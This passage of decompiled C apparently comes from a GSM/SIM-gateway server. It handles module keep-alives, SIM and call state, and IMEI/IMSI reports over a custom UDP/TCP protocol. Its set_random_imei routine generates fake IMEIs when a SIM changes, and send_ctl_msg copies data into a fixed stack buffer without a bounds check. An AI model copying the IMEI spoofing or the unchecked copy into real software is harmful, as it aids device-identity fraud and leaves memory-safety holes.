    local_20.sa_data[4] = '\0';
    local_20.sa_data[5] = '\0';
    local_20.sa_data[6] = '\0';
    local_20.sa_data[7] = '\0';
    local_20.sa_data[8] = '\0';
    local_20.sa_data[9] = '\0';
    local_20.sa_data[10] = '\0';
    local_20.sa_data[0xb] = '\0';
    local_20.sa_data[0xc] = '\0';
    local_20.sa_data[0xd] = '\0';
    local_10 = 0x10;
    do {
      local_8 = recvfrom(param_3,local_420,0x400,0,&local_20,&local_10);
      if (-1 < local_8) {
        handle_net_msg(param_1,local_420,local_8,&local_20,local_10,0,param_3);
        return;
      }
      piVar2 = __errno_location();
    } while ((*piVar2 == 0xb) && (bVar1 = local_c < 5, local_c = local_c + 1, bVar1));
    logsyserr(0,"svr_callback","svr.c",0x89);
  }
  return;
}



/* FUNCTION cli_tcp_callback @ 08055c78 */

void cli_tcp_callback(undefined4 param_1,uint param_2,int param_3)

{
  undefined1 local_408 [1024];
  ssize_t local_8;
  
  if ((param_2 & 1) != 0) {
    memset(local_408,0,0x400);
    local_8 = recv(param_3,local_408,0x400,0);
    if (local_8 < 1) {
      logsyserr(0,"cli_tcp_callback","svr.c",0x98);
      cli_expiry(param_1);
    }
    else {
      handle_tcp_msg(param_1,local_408,local_8);
    }
  }
  return;
}



/* FUNCTION handle_net_msg @ 08055d2d */

void handle_net_msg(undefined4 param_1,int *param_2,undefined4 param_3,undefined4 param_4,
                   undefined4 param_5,undefined4 param_6,undefined4 param_7)

{
  char cVar1;
  char cVar2;
  int iVar3;
  int iVar4;
  
  if (*param_2 == 0x43215678) {
    iVar3 = param_2[1];
    cVar1 = (char)param_2[2];
    cVar2 = *(char *)((int)param_2 + 10);
    iVar4 = param_2[3];
    if ((cVar1 == '\x01') || (cVar1 == '\x03')) {
      handle_keep_alive(param_1,iVar3,cVar1,cVar2,param_2,param_3,param_4,param_5,param_6,param_7);
    }
    else if ((cVar2 == '\x02') && ((cVar1 == '\x14' || (cVar1 == '\x15')))) {
      handle_module_call_state(param_1,0,cVar1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && ((cVar1 == '\x1f' || (cVar1 == '\x1e')))) {
      handle_module_login_state(param_1,0,cVar1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'P')) {
      handle_limit_time_query(param_1,0,iVar3,param_2);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'F')) {
      handle_module_call_limit(param_1,0,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'G')) {
      handle_module_log(param_1,0,iVar3,param_2,param_3,iVar4);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'H')) {
      handle_module_imei(param_1,0,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'J')) {
      handle_module_imsi(param_1,0,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'I')) {
      handle_module_smsid(param_1,0,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x01') && ((cVar1 == '\v' || (cVar1 == '\n')))) {
      handle_sim_state(param_1,0,cVar1,iVar3,param_2,param_3);
    }
    else if (cVar1 == 'd') {
      handle_network_checking_ack(param_1,0,iVar3,cVar2,iVar4,param_2);
    }
    else {
      handle_msg(param_1,0,iVar3,cVar2,param_2,param_3,iVar4);
    }
  }
  return;
}



/* FUNCTION handle_tcp_msg @ 080560ad */

void handle_tcp_msg(undefined4 param_1,int *param_2,undefined4 param_3)

{
  char cVar1;
  char cVar2;
  int iVar3;
  int iVar4;
  
  if (*param_2 == 0x43215678) {
    iVar3 = param_2[1];
    cVar1 = (char)param_2[2];
    cVar2 = *(char *)((int)param_2 + 10);
    iVar4 = param_2[3];
    if ((cVar1 == '\x01') || (cVar1 == '\x03')) {
      handle_tcp_keep_alive(param_1,iVar3,cVar1,cVar2,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && ((cVar1 == '\x14' || (cVar1 == '\x15')))) {
      handle_module_call_state(0,param_1,cVar1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && ((cVar1 == '\x1f' || (cVar1 == '\x1e')))) {
      handle_module_login_state(0,param_1,cVar1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'P')) {
      handle_limit_time_query(0,param_1,iVar3,param_2);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'F')) {
      handle_module_call_limit(0,param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'G')) {
      handle_module_log(0,param_1,iVar3,param_2,param_3,iVar4);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'H')) {
      handle_module_imei(0,param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'J')) {
      handle_module_imsi(0,param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x02') && (cVar1 == 'I')) {
      handle_module_smsid(0,param_1,iVar3,param_2,param_3);
    }
    else if ((cVar2 == '\x01') && ((cVar1 == '\v' || (cVar1 == '\n')))) {
      handle_sim_state(0,param_1,cVar1,iVar3,param_2,param_3);
    }
    else if (cVar1 == 'd') {
      handle_network_checking_ack(0,param_1,iVar3,cVar2,iVar4,param_2);
    }
    else {
      handle_msg(0,param_1,iVar3,cVar2,param_2,param_3,iVar4);
    }
  }
  return;
}



/* FUNCTION send_binding_state @ 08056411 */

void send_binding_state(undefined4 *param_1)

{
  ssize_t sVar1;
  undefined4 local_94;
  undefined4 local_90;
  undefined2 local_8c;
  int *local_14;
  undefined4 local_10;
  
  memset(&local_94,0,0x80);
  local_94 = 0x43215678;
  local_90 = param_1[7];
  local_8c = 0x5a;
  local_10 = 0xc;
  local_14 = (int *)*param_1;
  if (param_1[0xc] == 1) {
    sVar1 = send(param_1[0xd],&local_94,0xc,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_binding_state","svr.c",0xf9);
      cli_expiry(param_1);
    }
  }
  else {
    sVar1 = sendto(*local_14,&local_94,0xc,0x40,(sockaddr *)(param_1 + 0xe),param_1[0x12]);
    if (sVar1 < 0) {
      logsyserr(0,"send_binding_state","svr.c",0x100);
      local_14[0xe] = local_14[0xe] + -1;
      if (local_14[0xe] < 1) {
        reopen_sock(local_14);
      }
    }
    else {
      local_14[0xe] = 0x32;
    }
  }
  return;
}



/* FUNCTION handle_keep_alive @ 080565a1 */

void handle_keep_alive(int *param_1,undefined4 param_2,char param_3,char param_4,void *param_5,
                      size_t param_6,undefined4 *param_7,undefined4 param_8,int param_9,
                      undefined4 param_10)

{
  char cVar1;
  int iVar2;
  ssize_t sVar3;
  uint uVar4;
  char *pcVar5;
  int local_34;
  int local_30;
  int local_20;
  undefined4 local_18;
  undefined4 local_14;
  
  if (param_4 == '\x01') {
    local_34 = param_1[7];
  }
  else {
    local_34 = param_1[8];
  }
  local_20 = search_exist_id(local_34,param_2);
  if (local_20 == 0) {
    local_20 = client_create(param_1,param_2,param_4,param_5,param_7,param_8,param_9,param_10);
    if (local_20 == 0) {
      return;
    }
    dlog(0,"handle_keep_alive","svr.c",0x111,"client%d create!",*(undefined4 *)(local_20 + 0x1c));
    if (param_4 == '\x01') {
      local_30 = param_1[7];
    }
    else {
      local_30 = param_1[8];
    }
    datalist_append(local_30,local_20);
    if (*(int *)(local_20 + 0x28) == 0) {
      if ((local_scheduler == 0) || (sche_mode != 1)) {
        scheduler(param_1);
      }
      else {
        scheduler_fixed(param_1);
      }
    }
    else {
      scheduler_fixed2(param_1);
    }
  }
  else {
    iVar2 = md5cmp(*(undefined4 *)(local_20 + 0x4c),param_5);
    if (iVar2 != 0) {
      return;
    }
    dlog(0,"handle_keep_alive","svr.c",0x119,"client%d keepalive!",*(undefined4 *)(local_20 + 0x1c))
    ;
    *(int *)(local_20 + 0x30) = param_9;
    if (param_9 == 1) {
      *(undefined4 *)(local_20 + 0x34) = param_10;
    }
    else {
      *(undefined4 *)(local_20 + 0x38) = *param_7;
      *(undefined4 *)(local_20 + 0x3c) = param_7[1];
      *(undefined4 *)(local_20 + 0x40) = param_7[2];
      *(undefined4 *)(local_20 + 0x44) = param_7[3];
      *(undefined4 *)(local_20 + 0x48) = param_8;
    }
    send_dev_state(param_1[0xb],*(undefined4 *)(local_20 + 0x1c),*(undefined1 *)(local_20 + 0x26),
                   0xb);
    if (((param_3 == '\x03') && (param_4 == '\x02')) && (*(int *)(local_20 + 0x54) != 0)) {
      iVar2 = *(int *)(local_20 + 0x54);
      local_18 = 0xffffffff;
      local_14 = 0xffffffff;
      if (*(int *)(iVar2 + 0x84) != 0) {
        local_18 = *(undefined4 *)(*(int *)(iVar2 + 0x84) + 0x1c);
        local_14 = *(undefined4 *)(*(int *)(iVar2 + 0x84) + 0x20);
      }
      send_limit_time(local_20,0x2d,*(undefined4 *)(iVar2 + 0x6c),*(undefined4 *)(iVar2 + 0x70),
                      local_18,local_14,(int)*(char *)(iVar2 + 0x74),(int)*(char *)(iVar2 + 0x75),
                      (int)*(char *)(iVar2 + 0x76),(int)*(char *)(iVar2 + 0x77),1);
      if ((*(char *)(local_20 + 0x90) == '\x02') &&
         (*(int *)(*(int *)(local_20 + 0x54) + 0x50) != 0)) {
        uVar4 = 0xffffffff;
        pcVar5 = *(char **)(*(int *)(local_20 + 0x54) + 0x50);
        do {
          if (uVar4 == 0) break;
          uVar4 = uVar4 - 1;
          cVar1 = *pcVar5;
          pcVar5 = pcVar5 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(local_20,0x2b,*(undefined4 *)(*(int *)(local_20 + 0x54) + 0x50),~uVar4 - 1,1);
        send_ctl_msg(local_20,0x28,0,0,1);
      }
    }
  }
  sVar3 = sendto(*param_1,param_5,param_6,0x40,(sockaddr *)(local_20 + 0x38),
                 *(socklen_t *)(local_20 + 0x48));
  if (sVar3 < 0) {
    logsyserr(0,"handle_keep_alive","svr.c",0x135);
    param_1[0xe] = param_1[0xe] + -1;
    if (param_1[0xe] < 1) {
      reopen_sock(param_1);
    }
  }
  else {
    param_1[0xe] = 0x32;
  }
  start_timer(*(undefined4 *)(local_20 + 4),0xffffffff);
  if ((param_4 == '\x02') && (*(int *)(local_20 + 0x54) == 0)) {
    send_binding_state(local_20);
  }
  return;
}



/* FUNCTION handle_tcp_keep_alive @ 080569f6 */

void handle_tcp_keep_alive
               (int *param_1,undefined4 param_2,char param_3,char param_4,void *param_5,
               size_t param_6)

{
  char cVar1;
  int iVar2;
  int iVar3;
  ssize_t sVar4;
  uint uVar5;
  char *pcVar6;
  undefined4 local_30;
  undefined4 local_18;
  undefined4 local_14;
  
  iVar2 = *param_1;
  if (param_1[0xb] == 0) {
    iVar3 = tcp_client_init(param_1,param_2,param_4,param_5);
    if (iVar3 < 0) {
      return;
    }
    dlog(0,"handle_tcp_keep_alive","svr.c",0x146,"client%d create!",param_1[7]);
    param_1[0xb] = 1;
    if (param_4 == '\x01') {
      local_30 = *(undefined4 *)(iVar2 + 0x1c);
    }
    else {
      local_30 = *(undefined4 *)(iVar2 + 0x20);
    }
    datalist_append(local_30,param_1);
    if (param_1[10] == 0) {
      if ((local_scheduler == 0) || (sche_mode != 1)) {
        scheduler(iVar2);
      }
      else {
        scheduler_fixed(iVar2);
      }
    }
    else {
      scheduler_fixed2(iVar2);
    }
  }
  else {
    iVar3 = md5cmp(param_1[0x13],param_5);
    if (iVar3 != 0) {
      return;
    }
    dlog(0,"handle_tcp_keep_alive","svr.c",0x14f,"client%d keepalive!",param_1[7]);
    send_dev_state(*(undefined4 *)(iVar2 + 0x2c),param_1[7],*(undefined1 *)((int)param_1 + 0x26),0xb
                  );
    if (((param_3 == '\x03') && (param_4 == '\x02')) && (param_1[0x15] != 0)) {
      iVar2 = param_1[0x15];
      local_18 = 0xffffffff;
      local_14 = 0xffffffff;
      if (*(int *)(iVar2 + 0x84) != 0) {
        local_18 = *(undefined4 *)(*(int *)(iVar2 + 0x84) + 0x1c);
        local_14 = *(undefined4 *)(*(int *)(iVar2 + 0x84) + 0x20);
      }
      send_limit_time(param_1,0x2d,*(undefined4 *)(iVar2 + 0x6c),*(undefined4 *)(iVar2 + 0x70),
                      local_18,local_14,(int)*(char *)(iVar2 + 0x74),(int)*(char *)(iVar2 + 0x75),
                      (int)*(char *)(iVar2 + 0x76),(int)*(char *)(iVar2 + 0x77),1);
      if (((char)param_1[0x24] == '\x02') && (*(int *)(param_1[0x15] + 0x50) != 0)) {
        uVar5 = 0xffffffff;
        pcVar6 = *(char **)(param_1[0x15] + 0x50);
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar1 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(param_1,0x2b,*(undefined4 *)(param_1[0x15] + 0x50),~uVar5 - 1,1);
        send_ctl_msg(param_1,0x28,0,0,1);
      }
    }
  }
  sVar4 = send(param_1[0xd],param_5,param_6,0x40);
  if (sVar4 < 0) {
    logsyserr(0,"handle_tcp_keep_alive","svr.c",0x163);
    cli_expiry(param_1);
  }
  else {
    start_timer(param_1[1],0xffffffff);
    if ((param_4 == '\x02') && (param_1[0x15] == 0)) {
      send_binding_state(param_1);
    }
  }
  return;
}



/* FUNCTION handle_limit_time_query @ 08056d90 */

void handle_limit_time_query(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int local_24;
  undefined4 local_18;
  undefined4 local_14;
  
  local_24 = 0;
  local_18 = 0xffffffff;
  local_14 = 0xffffffff;
  if ((param_2 == 0) && (param_1 != 0)) {
    local_24 = search_exist_id(*(undefined4 *)(param_1 + 0x20),param_3);
  }
  else if (param_2 != 0) {
    local_24 = param_2;
  }
  if (local_24 != 0) {
    iVar1 = md5cmp(*(undefined4 *)(local_24 + 0x4c),param_4);
    if ((iVar1 == 0) && (*(int *)(local_24 + 0x54) != 0)) {
      iVar1 = *(int *)(local_24 + 0x54);
      if (*(int *)(iVar1 + 0x84) != 0) {
        local_18 = *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x1c);
        local_14 = *(undefined4 *)(*(int *)(iVar1 + 0x84) + 0x20);
      }
      send_limit_time(local_24,0x2d,*(undefined4 *)(iVar1 + 0x6c),*(undefined4 *)(iVar1 + 0x70),
                      local_18,local_14,(int)*(char *)(iVar1 + 0x74),(int)*(char *)(iVar1 + 0x75),
                      (int)*(char *)(iVar1 + 0x76),(int)*(char *)(iVar1 + 0x77),1);
    }
  }
  return;
}



/* FUNCTION handle_module_call_state @ 08056eda */

void handle_module_call_state
               (int param_1,int *param_2,char param_3,undefined4 param_4,undefined4 param_5)

{
  int iVar1;
  undefined4 local_20;
  int *local_10;
  int local_c;
  
  local_10 = (int *)0x0;
  local_c = 0;
  if ((param_2 == (int *)0x0) && (param_1 != 0)) {
    local_c = param_1;
    local_10 = (int *)search_exist_id(*(undefined4 *)(param_1 + 0x20),param_4);
  }
  else if (param_2 != (int *)0x0) {
    local_10 = param_2;
    local_c = *param_2;
  }
  if (local_10 != (int *)0x0) {
    iVar1 = md5cmp(local_10[0x13],param_5);
    if (iVar1 == 0) {
      *(char *)((int)local_10 + 0x27) = param_3;
      if (param_3 == '\x15') {
        local_20 = 0x15;
      }
      else {
        local_20 = 0x14;
      }
      send_dev_state(*(undefined4 *)(local_c + 0x2c),local_10[7],
                     *(undefined1 *)((int)local_10 + 0x26),local_20);
      if (param_3 == '\x15') {
        send_dev_state(*(undefined4 *)(local_c + 0x2c),local_10[7],
                       *(undefined1 *)((int)local_10 + 0x26),0x1f);
      }
      start_timer(local_10[1],0xffffffff);
    }
  }
  return;
}



/* FUNCTION handle_module_login_state @ 08056ff9 */

void handle_module_login_state
               (int param_1,int *param_2,byte param_3,undefined4 param_4,undefined4 param_5)

{
  int iVar1;
  undefined4 local_28;
  char *local_24;
  int *local_18;
  int local_14;
  
  local_18 = (int *)0x0;
  local_14 = 0;
  if ((param_2 == (int *)0x0) && (param_1 != 0)) {
    local_14 = param_1;
    local_18 = (int *)search_exist_id(*(undefined4 *)(param_1 + 0x20),param_4);
  }
  else if (param_2 != (int *)0x0) {
    local_18 = param_2;
    local_14 = *param_2;
  }
  if (local_18 != (int *)0x0) {
    iVar1 = md5cmp(local_18[0x13],param_5);
    if (iVar1 == 0) {
      if (param_3 == 0x1f) {
        local_28 = 0x1f;
      }
      else {
        local_28 = 0x1e;
      }
      send_dev_state(*(undefined4 *)(local_14 + 0x2c),local_18[7],
                     *(undefined1 *)((int)local_18 + 0x26),local_28);
      if (param_3 == 0x1e) {
        send_dev_state(*(undefined4 *)(local_14 + 0x2c),local_18[7],
                       *(undefined1 *)((int)local_18 + 0x26),0x14);
      }
      local_18[0x1a] = (uint)param_3;
      start_timer(local_18[1],0xffffffff);
      if ((param_3 == 0x1f) && (local_18[0x15] != 0)) {
        send_sys_state(*(undefined4 *)(local_14 + 0x2c),(short)local_18[8],
                       *(undefined4 *)(local_18[0x15] + 0x1c),local_18[7],"channel bind");
      }
      if (local_scheduler != 0) {
        if (param_3 == 0x1f) {
          local_24 = "Login";
        }
        else {
          local_24 = "Logout";
        }
        set_module_state(param_4,local_24);
      }
    }
  }
  return;
}



/* FUNCTION set_random_imei @ 0805719d */

void set_random_imei(undefined4 param_1,int param_2)

{
  long param3;
  long lVar1;
  char *pcVar2;
  char local_90 [128];
  int local_10;
  
  local_10 = 0;
  memset(local_90,0,0x80);
  if (*(char *)(param_2 + 0x26) == '\x01') {
    if (*(int *)(param_2 + 0x50) != 0) {
      free(*(void **)(param_2 + 0x50));
    }
    param3 = random();
    lVar1 = random();
    sprintf(local_90,"%.4d%.10d",lVar1 % 10000,param3);
    pcVar2 = strdup(local_90);
    *(char **)(param_2 + 0x50) = pcVar2;
    local_10 = get_dev(param_1,*(undefined4 *)(param_2 + 0x1c),1);
    if (local_10 != 0) {
      if (*(int *)(local_10 + 0x2c) != 0) {
        free(*(void **)(local_10 + 0x2c));
      }
      pcVar2 = strdup(local_90);
      *(char **)(local_10 + 0x2c) = pcVar2;
    }
  }
  return;
}



/* FUNCTION handle_sim_state @ 080572d3 */

void handle_sim_state(int *param_1,undefined4 *param_2,char param_3,undefined4 param_4,void *param_5
                     ,size_t param_6)

{
  int iVar1;
  ssize_t sVar2;
  undefined4 *local_18;
  int *local_10;
  
  local_18 = (undefined4 *)0x0;
  local_10 = (int *)0x0;
  if ((param_2 == (undefined4 *)0x0) && (param_1 != (int *)0x0)) {
    local_10 = param_1;
    local_18 = (undefined4 *)search_exist_id(param_1[7],param_4);
  }
  else if (param_2 != (undefined4 *)0x0) {
    local_18 = param_2;
    local_10 = (int *)*param_2;
  }
  if ((local_18 != (undefined4 *)0x0) && (iVar1 = md5cmp(local_18[0x13],param_5), iVar1 == 0)) {
    if (param_3 == '\v') {
      if (*(char *)(local_18 + 0x24) == '\x03') {
        set_random_imei(local_10,local_18);
      }
      if (local_18[0x15] == 0) {
        cli_expiry(local_18);
        local_18 = (undefined4 *)0x0;
      }
      if ((local_scheduler != 0) && (sche_mode == 1)) {
        return;
      }
      scheduler_force2(local_10);
      if (local_18 == (undefined4 *)0x0) {
        return;
      }
    }
    else if (param_3 == '\n') {
      if ((local_scheduler == 0) || (sche_mode != 1)) {
        scheduler_force2(local_10);
      }
      else {
        scheduler_fixed(local_10);
      }
    }
    if (local_18[0x15] != 0) {
      iVar1 = local_18[0x15];
      if (*(int *)(iVar1 + 0x30) == 1) {
        sVar2 = send(*(int *)(iVar1 + 0x34),param_5,param_6,0x40);
        if (sVar2 < 0) {
          logsyserr(0,"handle_sim_state","svr.c",0x1e8);
          cli_expiry(iVar1);
        }
      }
      else {
        sVar2 = sendto(*local_10,param_5,param_6,0x40,(sockaddr *)(iVar1 + 0x38),
                       *(socklen_t *)(iVar1 + 0x48));
        if (sVar2 < 0) {
          logsyserr(0,"handle_sim_state","svr.c",0x1ee);
          local_10[0xe] = local_10[0xe] + -1;
          if (local_10[0xe] < 1) {
            reopen_sock(local_10);
          }
        }
        else {
          local_10[0xe] = 0x32;
        }
      }
      if (param_3 == '\v') {
        cli_expiry(local_18);
      }
    }
  }
  return;
}



/* FUNCTION handle_module_call_limit @ 08057522 */

void handle_module_call_limit(int param_1,int *param_2,undefined4 param_3,int param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  int local_3c;
  int local_38;
  int *local_2c;
  int local_8;
  
  local_2c = (int *)0x0;
  local_8 = 0;
  if ((param_2 == (int *)0x0) && (param_1 != 0)) {
    local_8 = param_1;
    local_2c = (int *)search_exist_id(*(undefined4 *)(param_1 + 0x20),param_3);
  }
  else if (param_2 != (int *)0x0) {
    local_2c = param_2;
    local_8 = *param_2;
  }
  if (local_2c != (int *)0x0) {
    iVar7 = md5cmp(local_2c[0x13],param_4);
    if ((iVar7 == 0) && (local_2c[0x15] != 0)) {
      iVar7 = local_2c[0x15];
      iVar1 = *(int *)(param_4 + 0x20);
      iVar2 = *(int *)(param_4 + 0x24);
      iVar3 = *(int *)(param_4 + 0x28);
      uVar4 = *(undefined4 *)(param_4 + 0x2c);
      uVar5 = *(undefined4 *)(param_4 + 0x30);
      uVar6 = *(undefined4 *)(param_4 + 0x34);
      iVar8 = get_dev(local_8,*(undefined4 *)(iVar7 + 0x1c),1);
      if (iVar8 != 0) {
        *(int *)(iVar8 + 0x20) = iVar1;
      }
      *(int *)(iVar7 + 0x6c) = iVar1;
      if (*(int *)(iVar7 + 0x84) != 0) {
        *(int *)(*(int *)(iVar7 + 0x84) + 0x1c) = iVar2;
        *(int *)(*(int *)(iVar7 + 0x84) + 0x20) = iVar3;
      }
      if (iVar2 == -1) {
        local_3c = -1;
      }
      else {
        local_3c = iVar2 / 0x3c;
      }
      if (iVar1 == -1) {
        local_38 = -1;
      }
      else {
        local_38 = iVar1 / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(local_8 + 0x2c),*(undefined4 *)(iVar7 + 0x1c),local_38,local_3c,
                 iVar3,uVar4,uVar5,uVar6);
      if (*(int *)(local_8 + 0x3c) != 0) {
        write_log(*(undefined4 *)(iVar7 + 0x1c),iVar1);
      }
      if ((iVar1 == 0) || ((*(int *)(iVar7 + 0x84) != 0 && ((iVar2 == 0 || (iVar3 == 0)))))) {
        cli_expiry(local_2c);
        cli_expiry(iVar7);
      }
    }
  }
  return;
}



/* FUNCTION handle_module_log @ 08057769 */

void handle_module_log(int param_1,int *param_2,undefined4 param_3,int param_4,undefined4 param_5,
                      int param_6)

{
  int iVar1;
  int *local_1c;
  int local_10;
  
  local_1c = (int *)0x0;
  local_10 = 0;
  if ((param_2 == (int *)0x0) && (param_1 != 0)) {
    local_10 = param_1;
    local_1c = (int *)search_exist_id(*(undefined4 *)(param_1 + 0x20),param_3);
  }
  else if (param_2 != (int *)0x0) {
    local_1c = param_2;
    local_10 = *param_2;
  }
  if (local_1c != (int *)0x0) {
    iVar1 = md5cmp(local_1c[0x13],param_4);
    if (((iVar1 == 0) && (local_1c[0x15] != 0)) && (local_1c[0x25] != param_6)) {
      local_1c[0x25] = param_6;
      send_sys_state(*(undefined4 *)(local_10 + 0x2c),(short)local_1c[8],
                     *(undefined4 *)(local_1c[0x15] + 0x1c),local_1c[7],param_4 + 0x20);
    }
  }
  return;
}



/* FUNCTION send_module_utils_to_svr @ 08057857 */

void send_module_utils_to_svr
               (int param_1,int *param_2,undefined4 param_3,int param_4,int param_5,
               undefined1 param_6)

{
  int iVar1;
  int *local_14;
  int local_10;
  
  local_14 = (int *)0x0;
  local_10 = 0;
  if ((param_2 == (int *)0x0) && (param_1 != 0)) {
    local_10 = param_1;
    local_14 = (int *)search_exist_id(*(undefined4 *)(param_1 + 0x20),param_3);
  }
  else if (param_2 != (int *)0x0) {
    local_14 = param_2;
    local_10 = *param_2;
  }
  if (local_14 != (int *)0x0) {
    iVar1 = md5cmp(local_14[0x13],param_4);
    if (iVar1 == 0) {
      *(undefined1 *)(param_5 + param_4) = 0;
      send_module_utils(*(undefined4 *)(local_10 + 0x2c),local_14[7],param_4 + 0x20,param_6);
    }
  }
  return;
}



/* FUNCTION handle_module_imei @ 08057911 */

void handle_module_imei(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                       undefined4 param_5)

{
  send_module_utils_to_svr(param_1,param_2,param_3,param_4,param_5,0x5c);
  return;
}



/* FUNCTION handle_module_imsi @ 08057948 */

void handle_module_imsi(int param_1,int *param_2,undefined4 param_3,int param_4)

{
  char *__s2;
  char cVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  uint uVar5;
  int *local_1c;
  int local_14;
  
  local_1c = (int *)0x0;
  local_14 = 0;
  if ((param_2 == (int *)0x0) && (param_1 != 0)) {
    local_14 = param_1;
    local_1c = (int *)search_exist_id(*(undefined4 *)(param_1 + 0x20),param_3);
  }
  else if (param_2 != (int *)0x0) {
    local_1c = param_2;
    local_14 = *param_2;
  }
  if (local_1c == (int *)0x0) {
    return;
  }
  iVar2 = md5cmp(local_1c[0x13],param_4);
  if (iVar2 != 0) {
    return;
  }
  iVar2 = local_1c[0x15];
  if (iVar2 == 0) {
    return;
  }
  __s2 = (char *)(param_4 + 0x20);
  if ((char)local_1c[0x24] == '\x03') {
    if ((*(int *)(iVar2 + 0x98) == 0) || (iVar3 = strcmp(*(char **)(iVar2 + 0x98),__s2), iVar3 == 0)
       ) {
      if (*(int *)(iVar2 + 0x98) == 0) {
        pcVar4 = strdup(__s2);
        *(char **)(iVar2 + 0x98) = pcVar4;
      }
    }
    else {
      free(*(void **)(iVar2 + 0x98));
      pcVar4 = strdup(__s2);
      *(char **)(iVar2 + 0x98) = pcVar4;
      set_random_imei(local_14,iVar2);
      uVar5 = 0xffffffff;
      pcVar4 = *(char **)(iVar2 + 0x50);
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar4;
        pcVar4 = pcVar4 + 1;
      } while (cVar1 != '\0');
      send_ctl_msg(local_1c,0x2b,*(undefined4 *)(iVar2 + 0x50),~uVar5 - 1,1);
      send_ctl_msg(local_1c,0x28,0,0,1);
    }
  }
  iVar3 = get_dev(local_14,*(undefined4 *)(iVar2 + 0x1c),1);
  if (iVar3 != 0) {
    if (*(int *)(iVar3 + 0x30) != 0) {
      free(*(void **)(iVar3 + 0x30));
    }
    pcVar4 = strdup(__s2);
    *(char **)(iVar3 + 0x30) = pcVar4;
  }
  send_sim_imsi(*(undefined4 *)(local_14 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),__s2);
  return;
}



/* FUNCTION handle_module_smsid @ 08057b6e */

void handle_module_smsid(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4
                        ,undefined4 param_5)

{
  send_module_utils_to_svr(param_1,param_2,param_3,param_4,param_5,0x5d);
  return;
}



/* FUNCTION handle_msg @ 08057ba5 */

void handle_msg(int *param_1,undefined4 *param_2,undefined4 param_3,char param_4,void *param_5,
               size_t param_6)

{
  int iVar1;
  ssize_t sVar2;
  int local_24;
  undefined4 *local_18;
  int *local_10;
  
  local_18 = (undefined4 *)0x0;
  local_10 = (int *)0x0;
  if ((param_2 == (undefined4 *)0x0) && (param_1 != (int *)0x0)) {
    local_10 = param_1;
    if (param_4 == '\x01') {
      local_24 = param_1[7];
    }
    else {
      local_24 = param_1[8];
    }
    local_18 = (undefined4 *)search_exist_id(local_24,param_3);
  }
  else if (param_2 != (undefined4 *)0x0) {
    local_18 = param_2;
    local_10 = (int *)*param_2;
  }
  if (((local_18 != (undefined4 *)0x0) && (local_18[0x15] != 0)) &&
     (iVar1 = md5cmp(local_18[0x13],param_5), iVar1 == 0)) {
    iVar1 = local_18[0x15];
    if (*(int *)(iVar1 + 0x30) == 1) {
      sVar2 = send(*(int *)(iVar1 + 0x34),param_5,param_6,0x40);
      if (sVar2 < 0) {
        logsyserr(0,"handle_msg","svr.c",0x28d);
        cli_expiry(iVar1);
      }
    }
    else {
      sVar2 = sendto(*local_10,param_5,param_6,0x40,(sockaddr *)(iVar1 + 0x38),
                     *(socklen_t *)(iVar1 + 0x48));
      if (sVar2 < 0) {
        logsyserr(0,"handle_msg","svr.c",0x294);
        dlog(0,"handle_msg","svr.c",0x295,"cli%d fail",param_2[7]);
        local_10[0xe] = local_10[0xe] + -1;
        if (local_10[0xe] < 1) {
          reopen_sock(local_10);
        }
      }
      else {
        local_10[0xe] = 0x32;
      }
    }
  }
  return;
}



/* FUNCTION send_ctl_msg @ 08057d94 */

void send_ctl_msg(undefined4 *param_1,undefined2 param_2,undefined1 *param_3,int param_4,
                 undefined4 param_5)

{
  ssize_t sVar1;
  int iVar2;
  undefined1 *puVar3;
  undefined4 local_98;
  undefined4 local_94;
  undefined2 local_90;
  undefined1 auStack_8c [116];
  int *local_18;
  size_t local_14;
  
  memset(&local_98,0,0x80);
  local_98 = 0x43215678;
  local_94 = param_1[7];
  local_14 = 10;
  if ((param_3 != (undefined1 *)0x0) && (param_4 != 0)) {
    puVar3 = auStack_8c;
    for (iVar2 = param_4; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = *param_3;
      param_3 = param_3 + 1;
      puVar3 = puVar3 + 1;
    }
    local_14 = param_4 + 0xc;
  }
  local_18 = (int *)*param_1;
  local_90 = param_2;
  if (param_1[0xc] == 1) {
    sVar1 = send(param_1[0xd],&local_98,local_14,0x40);
    if (sVar1 < 0) {
      logsyserr(0,"send_ctl_msg","svr.c",0x2b5);
      cli_expiry(param_1);
    }
  }
  else {
    sVar1 = sendto(*local_18,&local_98,local_14,0x40,(sockaddr *)(param_1 + 0xe),param_1[0x12]);
    if (sVar1 < 0) {
